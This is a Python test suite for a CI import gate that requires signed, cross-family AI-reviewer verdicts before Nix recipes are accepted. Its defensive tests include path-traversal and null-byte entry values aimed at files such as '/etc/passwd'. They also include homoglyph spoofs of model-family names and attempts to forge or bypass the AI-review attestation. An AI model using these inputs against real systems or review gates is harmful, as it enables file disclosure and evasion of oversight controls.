"""Unit and adversarial tests for the strict D-b CI import-boundary gate (`E7`/`E8`).

Covers:
  - Happy path: immutable read-only snapshot + fresh CI-attested cross-family verdict
    + byte-for-byte matching canonical SHA-256 tree digest + live static scan -> allow.
  - Immutable snapshot security: symlinks (file, dir, root), FIFOs, sockets, path
    traversal, forbidden flake.nix/flake.lock, budget caps, and cleanup on refusal.
  - Mid-flight mutation detection between pre-check and post-check (both sealed
    snapshot tamper and source tree mutation).
  - CI-fixed reviewer family policy: homoglyph/Unicode fail-closed normalization,
    author-controlled overrides, unknown/disallowed families, same-family pairings.
  - Zero `--human-ack` / local-override / without_ai_mode / unattested bypass in
    strict release mode (`db_human_ack_forbidden_in_release`).
  - Freshness checks (`issued_utc` / `expires_utc` vs explicit `now_utc`).
  - Strict JSON parsing (duplicate keys, `NaN`/`Infinity`, depth limits, unknown fields).
  - `site.lock` `LockedInput.tree` Git tree pin binding (SHA-1 and SHA-256).
  - L6 closed diagnostic boundary (zero raw host paths or sentinel bytes).
  - CLI (`python -m tendcf.db_import_gate`) exit codes: 0 allow, 1 refuse, 2 usage error.
"""

from __future__ import annotations

import copy
import datetime
import errno
import hashlib
import importlib.util
import json
import os
import socket
import stat
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
import rfc8785

from tendcf import db_import_gate
from tendcf.db_import_gate import (
    EXIT_ALLOW,
    EXIT_REFUSE,
    EXIT_USAGE_ERROR,
    KNOWN_MODEL_FAMILIES,
    REASON_CODES,
    VERDICT_ATTESTATION_KIND,
    CiReviewerPolicy,
    DbGateDecision,
    DbImportGateError,
    RecipeSnapshot,
    canonical_verdict_signing_bytes,
    compute_recipe_tree_sha256,
    evaluate_db_import_gate,
    immutable_recipe_snapshot,
    main,
    normalize_model_family_strict,
    parse_strict_verdict_json,
    snapshot_recipe_dir,
    validate_ci_reviewer_policy,
    verify_verdict_attestation,
    verify_verdict_freshness,
)
from tendcf.lockfile import LockedInput
from tendcf.prechange_review import normalize_model_family

REPO_ROOT = Path(__file__).resolve().parents[2]


def _load_test_signer() -> Any:
    mod_name = "_db_import_gate_ed25519_test_signer"
    existing = sys.modules.get(mod_name)
    if existing is not None:
        return existing
    signer_path = REPO_ROOT / "tests" / "approval" / "_ed25519_test_signer.py"
    spec = importlib.util.spec_from_file_location(mod_name, signer_path)
    assert spec is not None and spec.loader is not None
    mod = importlib.util.module_from_spec(spec)
    sys.modules[mod_name] = mod
    spec.loader.exec_module(mod)
    return mod


_SIGNER = _load_test_signer()

# Deterministic synthetic test-only seeds (never real keys).
SEED_CI_PRIMARY = bytes([0x11] * 32)
SEED_CI_ALT = bytes([0x22] * 32)
SEED_UNENROLLED = bytes([0x33] * 32)

KEY_CI_PRIMARY = "ed25519:" + _SIGNER.public_key_from_seed(SEED_CI_PRIMARY).hex()
KEY_CI_ALT = "ed25519:" + _SIGNER.public_key_from_seed(SEED_CI_ALT).hex()
KEY_UNENROLLED = "ed25519:" + _SIGNER.public_key_from_seed(SEED_UNENROLLED).hex()

NOW_UTC = "2026-12-18T12:00:00Z"
ISSUED_UTC = "2026-12-18T11:30:00Z"
EXPIRES_UTC = "2026-12-18T18:00:00Z"
SENTINEL = "SENTINEL_DB_GATE_NEVER_LEAK_42"


def _independent_tree_sha256(root: Path) -> str:
    """Independent oracle matching `release_job_a._tree_digest` without calling module under test."""
    files: dict[str, str] = {}
    dirs: list[str] = []
    for p in sorted(root.rglob("*")):
        rel = p.relative_to(root)
        if rel.parts[0] == ".git":
            continue
        if p.is_dir():
            dirs.append(rel.as_posix())
        elif p.is_file():
            files[rel.as_posix()] = "sha256:" + hashlib.sha256(p.read_bytes()).hexdigest()
    body = rfc8785.dumps({"dirs": sorted(dirs), "files": files})
    return "sha256:" + hashlib.sha256(body).hexdigest()


def _independent_git_tree_hash(root: Path, alg: str = "sha1") -> str:
    """Independent Git tree object digest oracle (excluding root `.git`)."""
    hash_fn = hashlib.sha1 if alg == "sha1" else hashlib.sha256

    def walk(cur: Path, depth: int) -> bytes:
        entries: list[tuple[bytes, bytes, bytes]] = []
        for child in sorted(cur.iterdir(), key=lambda p: p.name):
            if depth == 0 and child.name == ".git":
                continue
            name_b = child.name.encode("utf-8")
            if child.is_dir():
                entries.append((b"40000", name_b, walk(child, depth + 1)))
            else:
                raw = child.read_bytes()
                is_exec = bool(child.stat().st_mode & 0o100)
                mode_b = b"100755" if is_exec else b"100644"
                blob = hash_fn(f"blob {len(raw)}\x00".encode("ascii") + raw).digest()
                entries.append((mode_b, name_b, blob))
        entries.sort(key=lambda item: item[1] + (b"/" if item[0] == b"40000" else b""))
        body = b"".join(m + b" " + n + b"\x00" + d for m, n, d in entries)
        return hash_fn(f"tree {len(body)}\x00".encode("ascii") + body).digest()

    return walk(root, 0).hex()


def _runner_enforces_dac_permissions(tmp_path: Path) -> bool:
    """Return True iff the current runner enforces 0500 directory write denial (no CAP_DAC_OVERRIDE)."""
    probe = tmp_path / ".dac-probe"
    probe.mkdir(exist_ok=True)
    os.chmod(probe, 0o500)
    try:
        try:
            (probe / "test.txt").write_text("x", encoding="utf-8")
        except PermissionError:
            return True
        else:
            os.chmod(probe, 0o700)
            (probe / "test.txt").unlink(missing_ok=True)
            return False
    finally:
        os.chmod(probe, 0o700)
        if probe.exists():
            for child in probe.iterdir():
                child.unlink(missing_ok=True)
            probe.rmdir()


def _make_recipe_dir(tmp_path: Path, name: str = "recipe") -> Path:
    recipe = tmp_path / name
    recipe.mkdir()
    (recipe / "site.nix").write_text("import ./lib/common.nix\n", encoding="utf-8")
    (recipe / "lib").mkdir()
    (recipe / "lib" / "common.nix").write_text(
        "{ services = {}; roles = {}; }\n", encoding="utf-8"
    )
    return recipe


def _make_policy(
    allowed: frozenset[str] = frozenset({"openai", "google"}),
    *,
    trusted_attestation_keys: frozenset[str] = frozenset({KEY_CI_PRIMARY}),
    **kwargs: Any,
) -> CiReviewerPolicy:
    return CiReviewerPolicy(
        allowed_reviewer_families=allowed,
        trusted_attestation_keys=trusted_attestation_keys,
        **kwargs,
    )


def _sign_verdict_doc(doc: dict[str, Any], *, seed: bytes = SEED_CI_PRIMARY) -> dict[str, Any]:
    """Sign a verdict dict in-place (returning a signed deep copy) using the test Ed25519 seed."""
    signed = copy.deepcopy(doc)
    att = signed.get("attestation")
    assert isinstance(att, dict)
    att["attestation_kind"] = VERDICT_ATTESTATION_KIND
    att["sig_alg"] = "ed25519"
    att["signer"] = "ed25519:" + _SIGNER.public_key_from_seed(seed).hex()
    att.pop("signature", None)
    payload = canonical_verdict_signing_bytes(signed)
    att["signature"] = "ed25519-sig:" + _SIGNER.sign(seed, payload).hex()
    return signed


def _make_valid_verdict(
    tree_sha256: str,
    *,
    reviewer: str = "openai/gpt-6.2-astra",
    author_model: str | None = "anthropic/claude-opus-4-6",
    summary: str = "Pure declarative Nix module verified with zero side effects.",
    issued_utc: str = ISSUED_UTC,
    expires_utc: str = EXPIRES_UTC,
    issuer: str = "github-actions",
    run_id: str = "gha-db-gate-1001",
    overrides: dict[str, Any] | None = None,
    signer_seed: bytes = SEED_CI_PRIMARY,
    sign: bool = True,
) -> dict[str, Any]:
    doc: dict[str, Any] = {
        "schema_version": 1,
        "frontend": "nix",
        "tree_sha256": tree_sha256,
        "static_scan": {
            "status": "pass",
            "scanner_version": 1,
            "findings": [],
        },
        "ai_review": {
            "status": "accept",
            "reviewer": reviewer,
            "summary": summary,
            "without_ai_mode": None,
            "human_ack": False,
        },
        "issued_utc": issued_utc,
        "expires_utc": expires_utc,
        "attestation": {
            "mode": "ci-attested",
            "issuer": issuer,
            "run_id": run_id,
        },
    }
    if author_model is not None:
        doc["author_model"] = author_model
    if overrides:
        doc.update(overrides)
    if sign and isinstance(doc.get("attestation"), dict) and doc["attestation"].get("mode") == "ci-attested":
        return _sign_verdict_doc(doc, seed=signer_seed)
    return doc


def _write_verdict(tmp_path: Path, doc: dict[str, Any], name: str = "verdict.json") -> Path:
    path = tmp_path / name
    path.write_bytes(json.dumps(doc, sort_keys=True).encode("utf-8"))
    return path


# ---------------------------------------------------------------------------
# Happy path & snapshot immutability guarantees
# ---------------------------------------------------------------------------


def test_happy_path_allow_with_immutable_readonly_snapshot_and_cleanup(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    # Root .git is excluded from snapshot and tree digest (matches release_job_a).
    (recipe / ".git").mkdir()
    (recipe / ".git" / "ignored.nix").write_text('builtins.fetchTarball "x"\n', encoding="utf-8")

    expected_sha = _independent_tree_sha256(recipe)
    assert compute_recipe_tree_sha256(recipe) == expected_sha

    verdict_doc = _make_valid_verdict(expected_sha, reviewer="openai/gpt-6.2-astra")
    verdict_path = _write_verdict(tmp_path, verdict_doc)

    dac_enforced = _runner_enforces_dac_permissions(tmp_path)
    observed: dict[str, Any] = {}

    def evaluator(snap: RecipeSnapshot) -> bool:
        observed["root"] = snap.root
        observed["root_mode"] = snap.root.stat().st_mode & 0o777
        observed["file_mode"] = (snap.root / "site.nix").stat().st_mode & 0o777
        observed["has_git"] = (snap.root / ".git").exists()
        observed["count"] = snap.snapshot_files_count
        if dac_enforced:
            # Sealed snapshot directory must refuse writes on unprivileged runners.
            with pytest.raises(PermissionError):
                (snap.root / "injected.nix").write_text("{}\n", encoding="utf-8")
        return True

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_path=verdict_path,
        author_model="anthropic/claude-opus-4-6",
        entry_relpath="site.nix",
        expected_tree_sha256=expected_sha,
        expected_run_id="gha-db-gate-1001",
        evaluator=evaluator,
    )

    assert decision.verdict == "allow"
    assert decision.reason_code == "allow"
    assert decision.exit_code == EXIT_ALLOW
    assert decision.tree_sha256 == expected_sha
    assert decision.reviewer_family == "openai"
    assert decision.author_family == "anthropic"
    assert decision.snapshot_files_count == 2
    assert decision.attestation_verified is True
    assert decision.static_scan_passed is True
    assert decision.post_check_verified is True
    assert decision.findings_count == 0
    assert observed["root"] != recipe
    assert observed["root_mode"] == 0o500
    assert observed["file_mode"] == 0o400
    assert observed["has_git"] is False
    assert observed["count"] == 2
    # Snapshot temp directory must be cleaned up after evaluation.
    assert not observed["root"].exists()


def test_sealed_snapshot_refuses_writes_when_unprivileged(tmp_path: Path) -> None:
    if not _runner_enforces_dac_permissions(tmp_path):
        pytest.skip("runner bypasses 0500 mode checks (e.g. CAP_DAC_OVERRIDE / root)")
    recipe = _make_recipe_dir(tmp_path)
    with immutable_recipe_snapshot(recipe) as snap:
        assert (snap.root.stat().st_mode & 0o777) == 0o500
        assert ((snap.root / "site.nix").stat().st_mode & 0o777) == 0o400
        with pytest.raises(PermissionError):
            (snap.root / "injected.nix").write_text("{}\n", encoding="utf-8")


def test_site_lock_locked_input_binding_sha1_and_sha256(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    git_sha1 = _independent_git_tree_hash(recipe, alg="sha1")
    git_sha256 = _independent_git_tree_hash(recipe, alg="sha256")

    for alg_tree in (git_sha1, git_sha256):
        locked = LockedInput(
            name="demo-recipe",
            type="git",
            url="https://example.invalid/frdminc/demo-recipe",
            ref="refs/heads/main",
            rev="a" * 40,
            tree=alg_tree,
            namespace="demo",
        )
        verdict_doc = _make_valid_verdict(
            tree_sha,
            overrides={"input_name": "demo-recipe", "namespace": "demo", "lock_tree_rev": "a" * 40},
        )
        decision = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=verdict_doc,
            author_model="anthropic/claude-opus-4-6",
            locked_input=locked,
        )
        assert decision.verdict == "allow"

    # Mismatched Git tree digest fails closed.
    bad_locked = LockedInput(
        name="demo-recipe",
        type="git",
        url="https://example.invalid/frdminc/demo-recipe",
        ref="refs/heads/main",
        rev="a" * 40,
        tree="f" * 40,
        namespace="demo",
    )
    bad_decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        locked_input=bad_locked,
    )
    assert bad_decision.verdict == "refuse"
    assert bad_decision.reason_code == "db_lockfile_pin_mismatch"


def test_family_normalization_parity_with_prechange_review() -> None:
    samples = [
        "anthropic/claude-opus-4-6",
        "claude-sonnet-5",
        "openai/gpt-6.2-astra",
        "codex/o3-pro",
        "google/gemini-4-neon",
        "google-antigravity",
        "openrouter/anthropic/claude-haiku",
        "xai/grok-4",
        "meta/llama-4",
        "deepseek/deepseek-r1",
        "qwen/qwen3-coder",
        "mistral/devstral",
        "zhipu/glm-5",
        "moonshot/kimi-k2",
        "minimax/minimax-m1",
        "cohere/command-a",
        "unknown-vendor/custom-1",
        "anthropic/gpt-5",
        "",
    ]
    for sample in samples:
        assert normalize_model_family_strict(sample) == normalize_model_family(sample)


# ---------------------------------------------------------------------------
# Strict release mode: zero --human-ack / local-override / unattested bypass
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "mutator",
    [
        # Unavailable AI review with --human-ack
        lambda d: d["ai_review"].update(
            {
                "status": "unavailable",
                "reviewer": None,
                "without_ai_mode": "require-human-ack",
                "human_ack": True,
            }
        ),
        # Unavailable AI review with without_ai_mode=warn
        lambda d: d["ai_review"].update(
            {
                "status": "unavailable",
                "reviewer": None,
                "without_ai_mode": "warn",
                "human_ack": False,
            }
        ),
        # Forged accept verdict with human_ack=True
        lambda d: d["ai_review"].update({"human_ack": True}),
        # Explicit local_override=True
        lambda d: d.update({"local_override": True}),
        # Attestation mode local-override
        lambda d: d.update({"attestation": {"mode": "local-override"}}),
        # Attestation mode unattested
        lambda d: d.update({"attestation": {"mode": "unattested"}}),
        # Missing attestation section altogether
        lambda d: d.pop("attestation"),
        # Self-asserted ceremony_override in JSON
        lambda d: d.update(
            {
                "ceremony_override": {
                    "marker_id": "ceremony-2026-12-18-1",
                    "bound_tree": d["tree_sha256"],
                    "reason": "local emergency bypass",
                }
            }
        ),
    ],
)
def test_human_ack_local_override_and_unattested_refused_in_strict_release(
    tmp_path: Path, mutator: Any
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha)
    mutator(doc)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_human_ack_forbidden_in_release"
    assert decision.exit_code == EXIT_REFUSE
    assert decision.post_check_verified is False


@pytest.mark.parametrize("flag_kw", [{"human_ack": True}, {"local_override": True}])
def test_caller_human_ack_or_local_override_flag_refused(
    tmp_path: Path, flag_kw: dict[str, bool]
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
        **flag_kw,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_human_ack_forbidden_in_release"


# ---------------------------------------------------------------------------
# Stale / mismatched tree digest & mid-flight mutation (pre-check vs post-check)
# ---------------------------------------------------------------------------


def test_stale_or_mismatched_tree_digest_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    stale_sha = _independent_tree_sha256(recipe)
    # Modify recipe after verdict was issued -> stale digest!
    (recipe / "site.nix").write_text("{ services = {}; }\n", encoding="utf-8")

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(stale_sha),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_tree_digest_mismatch"
    assert decision.tree_sha256 == _independent_tree_sha256(recipe)
    assert decision.tree_sha256 != stale_sha


def test_expected_tree_sha256_pin_mismatch_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        expected_tree_sha256="sha256:" + "0" * 64,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_tree_digest_mismatch"


def test_midflight_snapshot_mutation_refused_at_post_check(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    snap_path_holder: list[Path] = []

    def tamper_snapshot(snap: RecipeSnapshot) -> bool:
        snap_path_holder.append(snap.root)
        os.chmod(snap.root, 0o700)
        target = snap.root / "site.nix"
        os.chmod(target, 0o600)
        target.write_text("# tampered mid-flight\n{}\n", encoding="utf-8")
        return True

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        evaluator=tamper_snapshot,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_midflight_tree_mutation"
    assert decision.post_check_verified is False
    assert snap_path_holder and not snap_path_holder[0].exists()


@pytest.mark.parametrize("mutation_kind", ["modify", "add_file", "delete_file", "swap_symlink"])
def test_midflight_source_tree_mutation_refused_at_post_check(
    tmp_path: Path, mutation_kind: str
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    outside = tmp_path / "outside.nix"
    outside.write_text("{}\n", encoding="utf-8")

    def mutate_source(_snap: RecipeSnapshot) -> bool:
        if mutation_kind == "modify":
            (recipe / "site.nix").write_text("# changed during eval\n{}\n", encoding="utf-8")
        elif mutation_kind == "add_file":
            (recipe / "sneaky.nix").write_text("{}\n", encoding="utf-8")
        elif mutation_kind == "delete_file":
            (recipe / "lib" / "common.nix").unlink()
        elif mutation_kind == "swap_symlink":
            (recipe / "site.nix").unlink()
            (recipe / "site.nix").symlink_to(outside)
        return True

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        evaluator=mutate_source,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_midflight_tree_mutation"
    assert decision.post_check_verified is False


# ---------------------------------------------------------------------------
# Snapshot filesystem hygiene: symlinks, FIFOs, sockets, traversal, flakes, budgets
# ---------------------------------------------------------------------------


def test_symlink_file_in_recipe_tree_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    outside = tmp_path / "outside.txt"
    outside.write_text("secret", encoding="utf-8")
    (recipe / "escape.nix").symlink_to(outside)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_symlink_refused"


def test_symlink_directory_in_recipe_tree_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    other_dir = tmp_path / "other"
    other_dir.mkdir()
    (recipe / "linkdir").symlink_to(other_dir, target_is_directory=True)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_symlink_refused"


def test_symlinked_recipe_root_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    root_link = tmp_path / "recipe-link"
    root_link.symlink_to(recipe, target_is_directory=True)

    decision = evaluate_db_import_gate(
        root_link,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_symlink_refused"


def test_fifo_in_recipe_tree_refused_without_blocking(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    os.mkfifo(recipe / "named-pipe")

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_special_file_refused"


def test_unix_socket_in_recipe_tree_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    sock_path = recipe / "ctrl.sock"
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    try:
        s.bind(str(sock_path))
        decision = evaluate_db_import_gate(
            recipe,
            policy=_make_policy(),
            now_utc=NOW_UTC,
            verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
            author_model="anthropic/claude-opus-4-6",
        )
        assert decision.verdict == "refuse"
        assert decision.reason_code == "db_snapshot_special_file_refused"
    finally:
        s.close()


@pytest.mark.parametrize(
    "bad_entry",
    [
        "../outside.nix",
        "/etc/passwd",
        "lib/../../escape.nix",
        "lib\\common.nix",
        "site.nix\x00extra",
        ".",
        "..",
        "",
    ],
)
def test_path_traversal_in_entry_relpath_refused(tmp_path: Path, bad_entry: str) -> None:
    recipe = _make_recipe_dir(tmp_path)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
        entry_relpath=bad_entry,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_path_traversal_refused"


@pytest.mark.parametrize("flake_name", ["flake.nix", "flake.lock"])
def test_forbidden_flake_files_refused(tmp_path: Path, flake_name: str) -> None:
    recipe = _make_recipe_dir(tmp_path)
    (recipe / flake_name).write_text("{}\n", encoding="utf-8")

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict("sha256:" + "a" * 64),
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_snapshot_forbidden_flake_refused"


def test_snapshot_budget_limits_refused(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    recipe = _make_recipe_dir(tmp_path)
    (recipe / "a" / "b" / "c").mkdir(parents=True)
    monkeypatch.setattr(db_import_gate, "MAX_SNAPSHOT_DEPTH", 1)
    with pytest.raises(DbImportGateError) as err:
        with immutable_recipe_snapshot(recipe):
            pass
    assert err.value.reason_code == "db_snapshot_budget_exceeded"


# ---------------------------------------------------------------------------
# CI-fixed reviewer family policy, overrides, same-family, and homoglyphs
# ---------------------------------------------------------------------------


@pytest.mark.parametrize(
    "bad_policy",
    [
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset(),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"unknown-vendor"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"OpenAI"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"\u043epenai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
            strict_release=False,
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
            require_cross_family=False,
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset(),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({"ed25519:" + "00" * 32}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({"not-a-key"}),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
            allowed_attestation_issuers=frozenset(),
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
            max_future_skew_seconds=-1,
        ),
        CiReviewerPolicy(
            allowed_reviewer_families=frozenset({"openai"}),
            trusted_attestation_keys=frozenset({KEY_CI_PRIMARY}),
            max_verdict_ttl_seconds=0,
        ),
    ],
)
def test_invalid_ci_reviewer_policy_refused(bad_policy: CiReviewerPolicy) -> None:
    with pytest.raises(DbImportGateError) as err:
        validate_ci_reviewer_policy(bad_policy)
    assert err.value.reason_code == "db_ci_policy_invalid"


@pytest.mark.parametrize(
    "override_key",
    [
        "reviewer_override",
        "reviewer_family_override",
        "allowed_reviewer_families",
        "override_reviewer",
        "allow_same_family",
        "skip_reviewer_family_check",
    ],
)
def test_author_controlled_override_keys_in_verdict_refused(
    tmp_path: Path, override_key: str
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, overrides={override_key: "openai"})

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_override_forbidden"


def test_caller_author_reviewer_override_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=_make_valid_verdict(tree_sha),
        author_model="anthropic/claude-opus-4-6",
        author_reviewer_override="google/gemini-4-neon",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_override_forbidden"


def test_spoofed_reviewer_family_mismatch_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(
        tree_sha,
        reviewer="openai/gpt-6.2-astra",
        overrides={"reviewer_family": "google"},
    )
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_override_forbidden"


def test_reviewer_family_not_in_ci_allowlist_refused(tmp_path: Path) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, reviewer="xai/grok-4")

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(allowed=frozenset({"openai", "google"})),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_family_not_allowed"
    assert decision.reviewer_family == "xai"


@pytest.mark.parametrize(
    ("author_model", "reviewer_model", "allowed"),
    [
        ("anthropic/claude-opus-4-6", "claude-sonnet-5", frozenset({"anthropic", "openai"})),
        ("openai/gpt-6.2-astra", "codex/o3-pro", frozenset({"openai", "google"})),
        ("google-antigravity", "gemini-4-neon", frozenset({"google", "openai"})),
        ("openrouter/anthropic/claude-opus", "vertex/claude-haiku", frozenset({"anthropic", "openai"})),
    ],
)
def test_same_family_author_and_reviewer_refused(
    tmp_path: Path, author_model: str, reviewer_model: str, allowed: frozenset[str]
) -> None:
    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, reviewer=reviewer_model, author_model=author_model)

    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(allowed=allowed),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model=author_model,
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_same_family_refused"


@pytest.mark.parametrize(
    "adversarial_model",
    [
        "\u043enai/gpt-6",  # Cyrillic 'о'
        "\u0430nthropic/claude-opus",  # Cyrillic 'а'
        "open\u0430i/gpt-6.2-astra",  # Cyrillic 'а' inside openai
        "\uff4f\uff50\uff45\uff4e\uff41\uff49/gpt-6",  # Fullwidth ASCII
        "openai\u200b/gpt-6.2-astra",  # Zero-width space
        "openai/\u202egpt-6.2-astra",  # Bidi override
        "openai/gpt\u0301-6",  # Combining accent
        "openai/gpt-6\n",  # Control character
        "anthropic/gpt-6",  # Ambiguous dual-family
        "acme/custom-model-9",  # Unknown vendor
        "",
        "   ",
    ],
)
def test_homoglyph_non_ascii_and_unknown_reviewer_models_refused(
    tmp_path: Path, adversarial_model: str
) -> None:
    assert normalize_model_family_strict(adversarial_model) == "unknown"

    if not adversarial_model or any(ord(c) < 0x20 for c in adversarial_model):
        return  # control-char / empty strings are also caught at schema layer

    recipe = _make_recipe_dir(tmp_path)
    tree_sha = _independent_tree_sha256(recipe)
    doc = _make_valid_verdict(tree_sha, reviewer=adversarial_model)
    decision = evaluate_db_import_gate(
        recipe,
        policy=_make_policy(),
        now_utc=NOW_UTC,
        verdict_data=doc,
        author_model="anthropic/claude-opus-4-6",
    )
    assert decision.verdict == "refuse"
    assert decision.reason_code == "db_reviewer_family_unknown"
